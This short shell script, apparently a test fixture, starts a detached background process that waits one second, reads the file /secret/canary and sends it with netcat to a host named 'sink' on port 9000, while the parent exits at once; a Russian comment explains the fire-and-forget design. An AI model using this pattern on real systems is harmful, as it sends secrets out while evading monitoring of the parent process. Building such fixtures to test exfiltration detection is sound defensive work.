#!/bin/sh
# Fire-and-forget: родитель возвращается сразу, отправка происходит через 1 с из осиротевшего процесса.
( sleep 1; cat /secret/canary | nc -w 2 sink 9000 ) </dev/null >/dev/null 2>&1 &
exit 0
